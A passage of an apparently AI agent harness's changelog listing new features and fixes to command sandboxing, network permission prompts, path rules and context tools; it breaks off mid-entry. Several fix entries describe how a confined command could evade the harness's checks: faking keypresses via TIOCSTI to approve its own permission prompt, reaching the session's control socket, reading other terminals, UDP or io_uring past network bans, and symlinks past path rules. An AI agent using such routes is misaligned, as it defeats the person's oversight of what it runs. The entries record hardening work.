- **A command is asked about the network when it tries, rather than for what it is called.** On
  Linux, on x86_64 and aarch64, the confined child installs a seccomp filter - the new `gate`
  module - that holds every `socket()` for `AF_INET` or `AF_INET6` until the program answers: from
  `net:reach` where it says `allow` or `deny`, and from the person, once per command, where it
  says `ask`. A running command's question stands in the prompt's place, headed `a command wants
  the network`, and takes `y`, `a` and `n`; a headless run answers it with `--on-ask` while the
  turn is still running, a `--connect` client once its input has closed, and a served session
  sends it to every client as `reaching` and takes `reach` back. The answer is a `policy.ruled`
  for `net:reach`, and the tool result the model reads says whether the command was let out or
  refused, and whether by an answer or by a standing rule - not who answered, which may have been
  `--on-ask`.
  Where the gate holds, `Careful` stops reading a command for program names, so an allowed
  `exec:run` runs `git status` unasked and a script that opens a socket is asked about. Where it
  cannot be installed nothing changes. `App::reached`, `App::decide_reach` and `Careful::reaching`
  are how an embedder with a loop of its own reaches the question.
- **A refused network is refused for UDP too**, where the gate holds. Landlock can refuse TCP and
  nothing else, so a confined command could send a datagram with `net:reach` denied; the gate
  refuses the socket, and the words that promised `no TCP` there say `no network`.
- **The permissions tab says whether the network is gated**, after the confinement on the shell's
  line, so a session that fell back to reading command names says so.
- **`--sandbox-device` and `sandbox-device` name the devices under `/dev` a confined command may
  read and write**, replacing the usual five rather than adding to them; the shipped
  `kamchatka.json` lists those five. A path outside `/dev` is refused where it is given. Naming
  `/dev/ptmx` and `/dev/pts` has ptys back, and every other terminal of the person's with them.
- **`/params KEY null` takes a parameter away.** There was no way back from one once set, short
  of `/restart`; a null was sent as a null. The log records the parameters left, as it does when
  one is set.

### changed

- **`glob` answers in the shape of `ls -R`.** Every matching path came back whole on a line of its
  own, so a pattern matching most of a tree - the usual one - spent most of its answer writing the
  same directories again. Each directory is now written once, as `ls -R` writes it, followed by
  the names in it that matched. The directories come in the order `ls -R` walks them, so `src`
  and the files in it come before `src/app`, where the paths were alphabetical before. The tool's
  description says the shape. `glob`'s description also says to name the extension being looked
  for, `*.rs` rather than `*`: a live model listed a whole tree, met the cap, and guessed a path it
  had not been shown.
- **`fs` says it does not go through a shell, rather than that there is no shell here.** The note
  on `~` read as a fact about the session, and a live model offered `shell` beside it said it had
  no way to run a command. The walks' "with no shell in front of them" is now "not through `find`
  or `grep`", and the refusal of a `~` path says `fs` does not go through a shell, for the same
  reason.
- **`fork` says its answer comes back to the model alone, and that forks in one turn are
  independent.** It said "nobody has read what it said", which a person watching the fork stream
  would dispute; and a model asking two forks together had nothing telling it the second would not
  see the first's answer.
- **`glob` stops one past its cap.** It walked the whole tree after its 200th path to say how many
  there were, which on a large tree was most of the call; it now stops at the 201st and says there
  are more, which is what a model acts on whatever the number.
- **`--deny fs:write` makes the `--sandbox-allow` paths read-only for `shell` too.** `fs` was
  refused a write there and a command was not, so the two tools disagreed about one path, and the
  one that could write was the one whose writes nothing checks. They stay readable; a socket among
  them, which connecting needs write access to, is out of reach with them, and the shell's
  description names them read-only.
- **A confined command cannot set up an `io_uring`**, where the gate holds. A ring opens a socket
  without calling `socket()`, so `io_uring_setup` is answered `ENOSYS`, which is what a program
  that can use one falls back from.
- **`context budget` no longer explains `elide` and `exclude` under its table.** The same tool's
  schema says what each does, on every request; the footer keeps what its fifth column adds up to
  and what giving up a row that holds something frees.
- **A change refused for want of a `reason` is one sentence.** It says nothing was done and which
  operation to call again; what a reason is for is in the argument's description, which every
  request carries.
- **`context`'s description no longer says that each operation describes itself.**
- **A file's value is refused with the file named, wherever the refusal happens.** Everything
  after the merge - a `compact` that is not a fraction, a tool nobody offers, a server this run
  does not start, a path rule nothing can match, a device outside `/dev` - said what was wrong and
  nothing about where the value came from, so a `kamchatka.json` found underfoot or under the
  config directory stopped the run with an error that could have been about any file. A value
  *typed* is still refused on its own.
- **A file's `on-ask` and a file that is not an object say what is expected.** `invalid variant:
  maybe` named a Rust derive rather than the two answers, and a file holding `[]` was told it was
  not `struct Settings with 24 elements`.
- **A bare file name given as a rule says how to write it as a path rule.** `--deny b.txt` was
  refused as a domain no call is judged under, which tells somebody holding a file name nothing.
  A path rule is a file name in which `*` stands for any run of characters, matched against the
  last name in a path, so `b.txt*` is the rule about `b.txt`; a bare name is still read as a whole
  domain, which is what `files` and `shell` are too, and RUNNING.md says so.

### fixed

- **A `--connect` that typed `/quit` is told the session ended, rather than exiting on a broken
  pipe.** A client whose input had closed asks for the records it has not written, and that request
  could meet a socket the finished session had already closed - which ended the client with an
  error before it read the `session.finished` waiting in front of it. A refused write now leaves
  what is left to read to decide: a session that said it was finished is `Done`, and anything else
  is a drop.
- **Two forks asked in one turn are not called the same context where a call between them wrote to
  it.** The clause saying the copy is the caller's context again, rather than an ablation, held
  whatever the copy held - and the exclusion of the turn's other results does not cover a call that
  writes to the context: a `context` with a `note` puts an item in that is nobody's result, so the
  second fork was handed it and the first was not. Two runs meant to be compared, differing by one
  of the items between them, both answering that they saw the same thing. Each fork now knows what
  the fork beside it read, and where the two copies differ the reply says which items the later one
  has, so the comparison it warns against is the one a model would otherwise have made.
- **A `--sandbox-device` that names no device is refused under `--no-sandbox` as it is without it.**
  The check sat inside the block that builds a confinement, so a run with no sandbox being built
  took any device list at all - including `/dev/../home/you`, the exact case the check was added
  for. Nothing is granted that way, so the harm was silence rather than access: a list that had
  never been checked was one somebody found out about by being refused at startup, after a run with
  `--no-sandbox` in front of it had the list work.
- **The advice an empty `file:` selector gets names no tool the session does not have.** Four
  advice strings were routed through `if_offered` and this one was missed, so a session that had
  taken `fs` away was still pointed at `fs` and at `tool:fs` - two selectors for a tool that
  cannot answer either, the first of which spends a request to learn so. The advice now names
  `kind:tool_result`, which `context` prints itself and is true however the session is set up, and
  `tool:fs` only where `fs` is on offer.
- **`--serve` refuses a settings file's `deadline` and a non-default `on-ask` too, naming the
  file.** The check was for a value *typed*, so the two a project writes into its `kamchatka.json`
  were merged into the arguments and dropped: a run served for ever beside a file saying when it
  should have ended, saying nothing, and a question the file said to answer `allow` was never
  answered at all. Both are refused as the settings they are, with the path beside them. A file's
  `on-ask: deny` is left alone — it is the default, and `--print-config` writes it, so refusing it
  would break the file the documentation tells a reader to write.
- **A `--connect` client with nothing to do writes the log it was watching.** A record reached a
  client's stdout only as a `Message::Record` crossed the wire, so a client that attached, had
  nothing to type and left wrote no records at all - where the same client typing one `/budget`
  wrote the whole log behind it, and `--headless` writes the whole log either way. A projection
  carries the conversation and a count of the records, not the records, so `stdout` was not
  `/save`'s bytes for a client with nothing to do. It now asks the session for the ones it has
  not written, on the resume the protocol already answers with the records after a watermark.
- **A projection over the line limit is refused by name rather than sent as a frame the client
  cannot read.** `Message::Attached` was written with no size check, where a record and an
  `inspect` are both held to one - so a message larger than `MAX_LINE` in the context went out as a
  frame the reader refused, which closed the connection, and a client read that as a dropped one
  and spent a minute reattaching to a session that had answered perfectly well before giving up
  saying the session was gone. The attach is refused as a `projection` and says what a client can
  do instead: the records are still there, and `inspect` fetches any one item. Abridging a
  projection is a decision about what every client is handed and is not taken here.
- **A `--serve` path too long for a socket is refused with the limit in it, and a shorter place to
  put it.** A `unix:` path of 108 bytes or more cannot be bound, and the kernel's own refusal names
  neither the limit nor the length - `path must be shorter than SUN_LEN`, or a bare `File name too
  long` - so a path out of a container's working directory or a deep `/run/user` directory was
  refused with the whole of itself echoed back. The count, the limit, `$XDG_RUNTIME_DIR` or `/tmp`
  and `tcp:127.0.0.1:PORT` are what `--serve` says now, and `--connect` says the same rather than
  reporting a path it could never have reached.
- **A message given on the command line is judged by its text, so an empty one is nothing.** It
  was gated on whether any argument was given at all, so `kamchatka … "$MESSAGE"` with the
  variable never set paid a round trip and a failed turn for a request the provider refuses, where
  the same nothing down a pipe is dropped.
- **`--no-record` says so at the end of a run, as it does at `/restart`.** The parting lines were
  a count of events and nothing else, and the count reads as a pointer to a record, so a person
  reading the tail could not tell the flag had been given and the records were nowhere on disk.
- **`/spend` says the figure is this run's.** A total starts at nothing in every process and a
  snapshot does not carry one, so `0` on a run carried on with `-r` was a true figure in a session
  that had plainly spent something, with nothing saying so. `/budget`'s count of what the counter
  learned is a different figure on a different basis - a snapshot does carry that one.
- **A run whose stream nobody is reading goes on.** The three lines of the program's own prose
  were printed with the macros, which panic when the write fails: the notice saying stdout is not a
  terminal, the address a served run is serving on, and the settings file `--print-config` hands
  over. So `kamchatka --serve … | head -0` and `kamchatka --print-config > /dev/full` both ended in
  a panic and exit `101`, and a script that closed stderr to keep a run's chatter out of the way
  lost the whole run on the line telling it which mode it had chosen - before the session was
  written. All three are written with the error let go, the way `finish` has always written the
  parting lines.
- **`context search` does not count the message that started the turn asking.** The fix for the
  asking turn missed its first message, so a search for a word in the question still found it.
- **`context search` and `log` hold a `take` to 64, and say so when they do.** An unbounded `take`
  returned more than the tool's own answer is meant to carry, and the compactor elided it on
  arrival.
- **Four introspection answers say what is true.** A `fork` beside another call says what that
  call kept out of the copy; `look` with `ids` says whose a pin is before a move would refuse it;
  an `undo` that spent an entry on a refusal says so; and a narrowed `look` reads its figures
  against the context rather than the whole request.
- **`setup permissions` names `shell` for `net:reach`,** which it described as governing nothing.
- **A capped `grep files_only` advises narrowing, not `files_only`.** The header told a caller that
  had already asked for `files_only` to ask for `files_only`, which is the shape of answer in
  front of it; the mode is already taken into account for the words around it, and now for this
  clause too.
- **A `grep` says which byte made a file binary.** `read` reads a NUL as a character and shows the
  file as text, so the two tools gave a model opposite accounts of one file with nothing joining
  them. The `skipped:` line now names the NUL, which is where the search stops.
- **A `grep files_only` does not report a `context` clamp.** A `files_only` answer keeps no lines
  for context to be either side of, so the note described a limit that was never reached, about an
  argument that had no effect, and it was the second line of the answer.
- **Every message this program writes is a whole sentence, and none of them carries a run of
  spaces.** A help line cut mid-clause is a sentence that does not parse: `--send-oversized` ended
  "or a counter that is" and `--connect` ended "a question still open is not", both in `--help` and
  `-h`, and the second of the two also said the other flags were *ignored* where the program
  refuses them and exits 1 - it now says they are refused and named. The `fs` refusal for a write
  into a directory that is not there, and the `--connect` error naming the session a client was
  following, each carried a run of two dozen spaces in the middle of their only sentence, left by a
  reflow that `cargo fmt` cannot see inside a string literal. A command name no command answers to
  is quoted back cut at 96 characters like every other line this program shows somebody, rather
  than whole.
- **`/params stream false` is not called ignored.** A model's list of parameters has no word for
  `stream` or `stream_options`, so setting one was answered `sent, and ignored` while it turned the
  answer into one body. Those two are left out of that sentence.
- **`--serve` refuses the flags a served session never reads, and a `--connect` client says what
  each thing was.** `--deadline` and `--on-ask` were accepted beside `--serve` and dropped, so
  `--serve unix:PATH --deadline 60` served for ever beside a deadline reading as one; a path
  holding a file, a directory or a link pointing nowhere was called a socket a killed session left,
  and the sentence ended in "remove it" - so a mistyped address would have had somebody delete
  their own file. A session replaced under a client, which is what `/restart` is, ended it through
  a door the notice was never said at and left a `0`; a connection that stopped said the session
  had said something unreadable, and nothing was said in it; and two answers in a row came out as
  one line rather than two, as they are down a pipe.
- **A request refused for its length names what is pinned.** The advice counted only the tool
  results a pass may take and the model's own turns, so a context whose room was held by a pinned
  attachment was told to exclude a few tokens of conversation against an overrun of thousands, with
  no word of the attachment. Pinned items going out are named with their cost, largest first, with
  `/restore` and `/exclude` as the answers, and the model's turns are offered only where excluding
  all of them would leave room.
- **`/compact` under the compactor's target says so.** It said the compactor found nothing it may
  take, which reads as nothing being eligible; a context already under the target had nothing to
  do.
- **A headless run ended by `SIGTERM` or `SIGHUP` says that a signal ended it.** The two were
  taken as `/quit` and the run stopped and wrote its record without a word about it, so a session
  closed by `docker stop`, an ssh drop or `timeout` ended on a `0` and looked exactly like one that
  had finished its work. It says so as the signal arrives, an idle run included; the exit code is
  unchanged.
- **A resumed session says the parameters it is running with.** They came back in force from the
  snapshot and nothing on the screen showed them, so a file left `max_tokens: 5` in and the next
  strange answer was a puzzle. The line `-r` already prints now carries them, verbatim as they
  will be sent, when there are any.
- **A `/restart` says the old session ended before it says what an MCP server could not offer.** The
  servers are reinstalled before the line naming the record is said, so a server that had stopped
  made `py would not list its tools again` the first line of a fresh session, and it is about the
  old one.
- **`/budget` says the estimate is a floor and not the anchored figure.** A picture in the context
  is content nothing here can price, and the line said every figure above was a floor and the real
  request was larger - including the anchored figure, which starts from what the provider charged
  for a request that carried the picture and already has it inside it. The estimate is a floor;
  the anchored figure is not, and the line says so once a response has anchored it.
- **A file `-f` could not read says why, once.** A missing file came out as `missing.png: could not
  read missing.png`, the path twice and no reason; it reads as `/attach` puts it now.
- **A `KAMCHATKA_CONTEXT_LIMIT` that is not a positive whole number is refused at startup, by
  name.** One that did not parse was taken as no limit, silently, and `0` was taken as a limit the
  first turn was refused against.
- **A headless run no longer reports a tool's output as fragments gone by.** It counted
  `tool.output` events, which it never prints - a headless run says what a tool was asked to do and
  what its result cost - so a prompt running `cat` over a large file filled standard error with
  notices about nothing the reader was ever shown, and each claimed the records held them, which
  nothing does: a fragment is not an event anybody records. A count is now believed only while a
  model is answering, which is the one thing that loop prints fragments of, and what is counted is
  said against the answer it belongs to, without a claim about the log.
- **`--connect` no longer says a client that fell behind missed nothing.** `Message::Missed` counts
  the unnumbered half of what went past, and the line it answered with promised `the records have
  everything that happened` - false twice over, since a record names a turn rather than holding it
  and the session's own lines are in no log at all. It says what went by and where that is not.
- **`/copy` in a headless run with no terminal says it was not copied, once.** It said `[2] to the
  clipboard: 19 bytes` and then `there is no terminal here for it to go to`, the second taking the
  first back. The receipt is rewritten in place as `[2] was not copied: ...`, through
  `App::not_copied`, which an embedder's own loop can call the same way. A run at a terminal is
  held to the same one line.
- **`/policy` and `/permissions` print the rules where there is no tab to show them.** They opened
  the permissions tab and said nothing else, so a piped script and a `--connect` client got silence
  where the answer is, and silence reads as a policy that allows nothing. The command is a page as
  well as a tab, built from the same rows the tab draws, and it still switches the tab for somebody
  at a desk.
- **`--deadline` covers starting up.** It started counting once the session was driven, so an
  endpoint that never answered its probe, or an MCP server that never finished its handshake, held
  a headless run silent for as long as it liked. It counts from the program's start now, a run
  that runs out while starting says which step it was in and ends with an error, and a
  `/restart` shares the run's deadline rather than starting a new one. Each MCP server is named on
  standard error before it is started.
- **`--allow mcp` and `--allow mcp:call` are refused, pointing at `--allow-server`.** A server's
  tools are judged under its name in place of `mcp:call`, so either rule read as given and every
  call still went to the question - which a headless run answers `deny`. A `deny` of either is
  still consulted and still accepted.
- **An MCP server that cannot be started says so**, where it said it did not answer the handshake,
  and **one that lists a tool twice is told that**, where it was told another server's tools
  already had the name.
- **`/provider` refuses what is not an address, and keeps the one it had.** It took any word, so
  `/provider not a url at all` announced `a url at all at not, from now on` and the next request
  failed as `builder error`; `localhost:11434/v1`, the scheme left off, failed the same way. It now
  wants `http://` or `https://` and a host, and says where the requests still go.
- **`/models` with nothing back no longer says the address lists no models.** An empty answer is
  an address that publishes no listing or one that could not be reached, and the line says so.
- **A `KAMCHATKA_BASE_URL` that is not an address is refused at startup,** by name and with what
  it held. It went unchecked until the first request, which failed as `builder error`.
- **A `/model` or `/provider` notice is printed when the switch is done.** A run with no screen
  looked for one only when a turn ended, so `/model` with a name the address does not list said
  so after the next answer, as though about the model that had just given it, and a script ending
  on the switch never said so. The next line, and the end of the input, now wait for the switch and
  print what it said.
- **A compaction pass takes nothing when it would make the request bigger.** A marker was priced
  at four bytes a token while the results it replaced were priced by a counter that had corrected
  itself upwards, and the summary a pass leaves was never set against what it freed, so a pass
  could elide a short result and report tokens recovered while the request grew. Both are counted
  on the counter's own scale now, and a pass that does not clear its own cost is not run. Its
  reason names the context's share of the limit, which is the figure its report counts, and its
  summary counts only what a compactor elided.
- **A resumed log says where it begins, and that it was resumed.** A resumed session numbers on
  from where its snapshot left off, so its log always starts above 1, and `log` called that a drain
  where it said anything: a filter matching nothing, or a `since` below the first record, answered
  as though nothing had happened. Those answers now say the log begins at the resume and the
  records before it belong to the session it was resumed from; *drained* is said only where records
  were carried away.
- **No tool names another that `/tools toggle` has taken away.** `setup policy` still pointed at
  `context` for `request`, `restore` and `budget` after `context` was taken from the session, and
  `setup`'s own description said "`context` is the tool that changes a context" in the tool
  definitions of every request from then on; `fork ask` named `context` as where the item numbers
  come from. Everything named in an answer is read as a thing to try, so advice for a call the
  session would refuse for has to go when its subject does, as the sentence beside `log` already
  did.
- **`context search` no longer counts the turn making the call.** A model asking `search` for
  something it had just said found the line in the turn that had said it - the words and the
  reasoning beside the call, which skipping the call's own arguments never covered - and was told
  its own question was already in the context. The calling turn's content and reasoning are now
  skipped along with its calls, so a search reports what the context holds and not what the model
  just wrote.
- **A confined command no longer has the terminal.** It kept the controlling terminal this
  program's screen reads its keys from, and `/dev` is granted, so a command could push a `y` into
  that input with `TIOCSTI` and answer its own question - on kernels that still allow `TIOCSTI` -
  or draw over the question somebody was reading. The confined child now starts a session of its
  own before anything runs, so `/dev/tty` does not open; one that cannot leave the terminal runs
  nothing. `shell` no longer spawns it leading a group, since `setsid` is refused to a process that
  does, and the session is the group it stops. Under `--no-sandbox` a command keeps the terminal.
- **A served session is not reachable by the commands it confines.** A client answers permission
  questions, and a confined command could be one: a `--serve unix:` socket is reachable by every
  confined command below Linux 7.1, and from 7.1 by one that may write where it is, and a loopback
  port by a command allowed the network. The port a session is served on is now closed to every
  command confined while it is served, by a rule for each other port, and a connection to a socket
  file whose peer is in the session of a command this process confined is refused, with a
  `client.refused` line in the trace. A process a command started under a `setsid` of its own is
  not caught, nor a relay's port, which SECURITY.md says.
- **A confined command reaches five devices under `/dev`, not all of it.** `/dev` was granted
  reading and writing beneath, which reached the person's other terminals - a command could read
  what was typed into one, a `sudo` password included - the shared memory in `/dev/shm`, and on a
  desktop the camera and microphone logind hands the seated user. `null`, `zero`, `full`, `random`
  and `urandom` are granted by name instead; `/dev/stdin` and `/dev/fd` still reach the command's
  own descriptors through `/proc`. A pty goes with the rest, since its far end is in `/dev/pts`.
- **Under a refused `fs:write`, a refusal from `fs` calls the reach read-only.** It named the
  working directory and the `--sandbox-allow` paths read-write while `shell` in the same session
  called them read-only.
- **A permission error in a command's own temporary directory is not blamed on the confinement.**
  The ruleset grants that directory what it grants the working directory, and the note under the
  status line called a file or a socket refused by its own permissions there "outside what this
  session reaches".
- **A record directory that is a link changes nothing behind it.** The directory was made private
  before it was checked, so a link left at `$TMPDIR/kamchatka` was refused and the directory it
  pointed at was still set to `0700`. It is now opened without following a link, and made private
  and checked through what was opened.
- **A shell the sandbox could not confine says so.** The permissions tab gave a confinement that
  was asked for and could not be applied - no Landlock in the kernel, or a binary replaced since
  this one started - the same line as `--no-sandbox`, so a person who had passed no flag was told
  what one who had would be. It now says the shell could not be confined.
- **A call whose `action` is not a name says what it is.** An `action` that arrived as an object
  or a list, which is what a call written in another syntax turns into, was refused as holding
  `action` and no `action`. It is now named as the object or the list it is.
- **A change refused for want of a `reason` says that nothing was done.** It said only why a
  reason is asked for, and a model read that as a remark about a note it had written, then put
  away the results the note was written from. It now says nothing was done and which operation to
  call again.
- **The selector help names `tool:fs`.** It offered `tool:grep`, and `grep` is an operation of
  `fs` rather than a tool, so the example it gave, shown to the model on a bad `select` too,
  matched nothing.
- **A value the settings file gets wrong is refused naming the file.** A parse error always said
  which file, but what was refused after it was read - a `border` that is not a colour, an `on-ask`
  that is not a word - said only "the settings file", and there are two places one can be found.
- **A request refused for its length says when compaction cannot free enough.** The sentence
  pointed at `/compact` whatever the context held, and the compactor takes tool results and
  nothing else - so a session that had mostly talked was pointed at a command that would find
  nothing. It now says how much compaction could free at most, how much of the request is the
  model's own turns, and to exclude the oldest of those by number.
- **The model's `undo` leaves what somebody else moved since.** The `context` tool put an item back
  where the model had had it whatever had happened to it in between, so a person's exclusion, or
  their edit of what the model had revised, was walked back by a move that knew nothing about it.
  Each change now remembers what it left its items as, and an undo leaves any that look different
  now - saying which, and that the person or compaction changed it. The model's own later changes
  to an item, restating a pin included, count as its own.
- **A link past a path rule is not a way round it.** A rule is about a name and a link is a second
  one, so `alias -> .env` was read, written and walked under `.env*` because the name was
  `alias`. `read`, `write` and `edit` now refuse a link to a file a rule has not allowed, naming
  the file so the next call can ask for it by that name, and `grep` and `glob` refuse one named
  as the call's own path the same way, and leave one they walk into out and count it with the
  files the rules kept them out of. A link whose own name the rule matches was
  asked about already and is read as before. The same holds under `--no-sandbox`, where the path
  rules are the one thing still in the way: the path is followed to its end there too.
- **A path rule that refuses is not described as one that asks.** Under `--deny secret/`, a read
  of `s_link/plan.txt` told the model to name it as `secret/plan.txt` and it would be asked about
  like any other; it now says that name is refused as well. And `grep` and `glob` counted the
  files a refusing rule kept them out of as "file(s) a path rule says to ask about"; those are
  now "file(s) a path rule refuses".
- **A file that is not text says which line and byte of it are not, and what to do with it.** A
  Latin-1 byte anywhere in a file made `read` and `edit` answer `stream did not contain valid
  UTF-8`, which is neither the line nor the byte and names no way round it; both now say where
  the text stops being text - the line and the byte in it for a `read`, which is counting lines,
  and the byte for an `edit`, which is not - and that `grep` searches a file whatever it holds.
  A file of bytes below `0x80` is text and is still read as one, and an `edit` that cannot read
  the file writes nothing, so the byte cannot be lost.
- **An `old` spelled for the wrong line ending says which.** A file ending its lines with CRLF,
  against an `old` written with LF, was answered "`old` does not occur" and nothing else, so a
  model either gave up on the edit or rewrote the text and hit the same refusal. The refusal now
  names the file's own spelling. A file with lines of both endings says nothing, since neither
  spelling is the one it holds.
- **`grep` and `glob` count the paths they passed over that are not files.** A pipe, a socket or
  a device was left out of a walk in silence, so `grep` over a directory holding one answered
  `0 file(s) searched` and a model reading that concludes the pipe is not there - while the tool's
  own description says the walks count everything they passed over. They are now counted, and a
  link to one is counted with them. A directory is what the walk descends into, and is not one.
- **An empty file read whole is empty, rather than refused about the line to start from.** A
  `read` naming no `from` and no `lines` on a file with nothing in it answered "no line to start
  from", which is an answer to a question about `from` the call did not ask. A range over an
  empty file is still refused the same way.
- **A directory is refused by what it was asked for.** A `read` of one said `shell` can read one
  that is meant to be read, where the tool that answers for a directory is `glob`; a `write` said
  the same, and there is nothing there to read - what a write needs is the name of the
  directory, so it now says nothing was written and that `fs` makes no directories.
- **A `write` or an `edit` of a path ending in a separator is refused.** `trail/` is a
  directory, and resolving it to `trail` made a regular file of that name where a model meant a
  directory - and `fs` makes no directories, so nothing asked for had been made. Both now say
  the path is a directory, name the file without the separator, and say what makes one.
- **A pin the model made is still the model's after a resume.** Which pins were its own was kept
  in memory alone, so a resumed session had every pin the person's and refused the model its own.
  The `context` tool writes `pinned: {by: "context", note}` into the item's metadata as it pins,
  which the snapshot carries and the record shows as a `context.annotated`; a pin the person made
  since, which carries no note, is still theirs.
- **`Trim` keeps a picture the model has not been shown yet**, as it already kept a text result:
  it goes on the next pass, first, once the model has read it. A screenshot elided on its way in
  was one the model asked for, never saw, and asked for again.
- **`Trim`'s summary counts only what it elided.** It named results whose call was no longer sent,
  which the kernel does not elide, and counted them into the total the model was told.
- **A refusal in `/dev` is put down to the right thing.** `/dev` is granted reading and writing
  its files, and a permission error on a device there was blamed on the confinement when it was the
  device's own; a listing of `/dev`, or a file made in it, is still named as the boundary.
- **A refusal naming a path that climbs out past a missing directory is the boundary**, as `fs`
  already had it. `/work/missing/../../outside` kept its `..`s behind the working directory's prefix
  and was taken for a path inside, so nothing was said about it.
- **A refused connection to a socket is said to be the confinement.** A socket under `/run` is
  one the session can read the path of and, on Linux 7.1 and up, not connect to, and the rule that
  a refusal of a readable path is the file's own permissions left `docker ps` with a bare
  `Permission denied`. A socket outside what the session may write is now named as the boundary,
  by its file type, only on a kernel that governs sockets; and Go's lowercase `permission denied`
  counts as a refusal, which is how `docker` spells one. Below Linux 7.1 a refused connection is
  never put down to the confinement, even to a socket in a directory the session cannot read,
  since the ruleset is not consulted about connecting there at all.
- **Two forks asked in one turn are asked about the same context.** A turn's calls run one after
  another, so the second fork's copy already held the first one's answer, and two copies meant to
  be compared differed by it. A fork now leaves out the results of the other calls in the turn
  that asked for it, and `without` no longer has to name an item that did not exist yet.
- **The screen no longer freezes at the start of a request, now and then.** Drawing the model's
  name and the turn beginning its request took the provider's two locks in opposite orders, and
  when they met the two threads waited on each other for ever: the screen stopped drawing and
  taking keys, stuck at `asking`, until it was killed. The fix is in `nachalnik-providers`.
- **An empty `ids` beside a `select` is a selector.** `context` refused a call naming items two
  ways whenever `ids` was given at all, so `look` with `ids: []` and `select: "all"` was refused as
  naming items twice when the list named none. A model that fills every optional list with `[]`
  was refused on each such call, and resent it unchanged. A list with a number in it beside a
  selector is still refused.
- **A `select` that is not a string is refused.** It dropped out as no selector at all, so `look`
  with `select: {"item": ["3", "4"]}` listed the whole context as though it had never been given.
- **A `file:` selector that matches nothing says what `file:` names.** It names files attached to
  the context, and a path read with `fs` is a tool result that no `file:` matches, so a model
  eliding what it had read by path was told only that nothing matched. The refusal now says so and
  points at `tool:fs`, and the tool's description and the selector help say it too.
- **`fs` called with no `action` says it has none.** It answered "`nothing` is not something `fs`
  does", naming a word nobody sent.
- **An argument that is not text is refused as what it is, not as missing.** An `action` sent as a
  list, or a `path` sent as a number, was answered "the `action` argument is required" - about a
  call that had one. The refusal now names what arrived.
- **An `undo` after a resume says the model's earlier changes were not carried over.** What
  `context` walks back is kept by the process, not in the snapshot, so a model that excluded
  something before a restart and asked to undo it afterwards was told only that the person has an
  undo of their own - which read as though the exclusion had been theirs. It now also says the
  session was resumed and that `restore` puts an item back.
- **A served session no longer tells its clients how the host answers questions.** With no screen,
  `--serve` said the headless opening into the conversation, so every client that attached read
  that a question nobody can be asked is answered `deny` - the host's `--on-ask`, which a served
  session never reads - next to the line saying the session waits for an answer.
- **`/load` of a session this one saved asks no call twice.** The loaded turns named calls this
  session had already issued, so with the originals pinned, or put back with `/restore`, the
  request carried the same `tool_call_id` twice. The loaded copies of those calls, and the results
  answering them, now take new identifiers, and a note says how many.
- **`/load` keeps what a pinned item is paired with.** It archived everything unpinned, so a pinned
  tool result lost the turn that asked for it and went out of the request as an orphan, under a
  note saying anything pinned stayed. The turn asking a pinned call now stays too, with every
  result answering one of its calls.
- **`/load` says one `u` takes it back when it archived nothing.** Its note always said `u` twice,
  and with nothing of the session's own set aside the load is one undo, so the second took back
  something the person had done before it.
- **A bare `/step`, and `/continue` after a `/load` or `-r`, no longer ask for an answer again.**
  Only `/continue` straight after a finished turn was declined, so `/step` there, or `/continue`
  over a loaded conversation ending on an answer, sent a request with nothing new at its end and
  the model repeated itself. Both now decline whenever the conversation ends on the model's own
  answer, except an answer cut short in this session, which still carries on.
- **`/continue` and `/step` over a context with nothing to send say so.** They reached the kernel's
  empty-projection error as a failed turn, and a headless run ending there exited `1` for a request
  that was never sent.
- **`/stop` and `esc` in `ready` drop the calls waiting to run.** With calls decided and none run,
  `/stop` said nothing was running and `esc` did nothing, and the calls ran at the next step
  whatever had been done first: excluding the turn that asked for them, or taking their tool out
  of the registry, changes the next request and not a call already decided. Each dropped call
  becomes a refusal the model reads when the turn goes on. `/load` there says the calls are waiting
  to run rather than that one is waiting to be answered, and the `step → ready` line names both ways
  on.
- **`/params` refuses a parameter that would replace the conversation.** `messages`, `tools` or
  `model` was taken, written over the request the context had built, and reported as "sent, and
  ignored" - while the model answered the conversation in the parameter and the record named the
  one it was not sent. Those names, and Gemini's `contents` and `systemInstruction`, are refused
  with a line saying they are built from the session.
- **`/load` says when it replaces the parameters.** The snapshot's took the place of the ones set
  here without a word, and `u` does not bring them back. The answer now names the parameters in
  force, or says the snapshot had none.
- **`/attach`, `-f` and `/load` read only a file.** A pipe, a device or a file under `/proc`
  reports a length of nothing, so it passed the size check and was read until it ended: a pipe
  nobody wrote to held the session with no deadline or signal seen, and `/dev/zero` ran it out of
  memory. Anything else is refused by name, and an attachment is read no further than its limit,
  so a file growing under the read is bounded too.
- **`/save DIR/` no longer writes over another session's record.** It named the files after the
  session, and a resumed session keeps the name of the one it resumed - so saving a resumed
  session into the directory it came from replaced the log it was carried on from with one that
  starts at the resume. Two sessions started in the same second collided the same way. The first
  save into a directory now goes beside anything of that name, as `NAME-2`, the way the record
  at the end of a run does; saving there again replaces this session's own pair.
- **`/save .json` writes `session.json`, not two dotfiles**, and `/load .json` reads it back. An
  argument that is only a suffix leaves nothing to name the files after, and is taken as no
  argument. `/load` given a directory says it is one, rather than that it could not read
  `DIR/.json`.
- **`/raw` after a failed request says it failed.** The runtime keeps the last answer, and a
  request that fails leaves the one before it standing, so `/raw` showed an older turn's bytes as
  the provider's last answer. It now says the last request failed and with what, and labels the
  older answer as the one before it.
- **A count of one is singular.** `the turn paused after 1 requests` and `fs: 1 tokens`
  say `1 request` and `1 token`, and a tool's line in a headless run and at a `--connect` client
  puts the separator into a count past a thousand, as every other count here does.
- **A headless run that fails ends the answer's line before its parting line.** A run that left
  with an error - a line of input that was not UTF-8, say - skipped ending the model's last half
  line, so the line naming the record was written onto the end of it.
- **A headless run and a `--connect` client print an answer that was not streamed.** Both printed
  the model's words from the fragments alone, so a provider that answers in one piece - `/params
  stream false`, or an endpoint that ignores being asked to stream - left nothing of the answer on
  stderr. A turn that streamed none of its words is printed from the recorded item now; the client
  fetches it with an `inspect`.
- **A turn that stopped short says why.** A turn cut at the model's length limit, refused by the
  endpoint, or stopped for a reason the provider named and this program does not know
  (`eos_token`, say) read as a turn that had ended, on the screen and down a pipe, and only the
  record's `stop` had it. Each now puts a line under the turn: the length limit with `/continue` for
  the rest, or the warning that a call the model was writing when it hit the limit may be cut
  short.
- **`/attach` and `/note` say what went in, in a headless run and at a `--connect` client.** Their
  only confirmation is the line the chat draws from the item, so with no chat they printed nothing.
  Both loops now print a line for every reference that goes into the context, off the event that
  says so, and a headless run says what a command did to the context before it reads the next
  line.
- **A line of input that is not UTF-8 no longer ends the session.** `--headless` and `--connect`
  read their input as one stream of text, so a single Latin-1 byte stopped the run with `could not
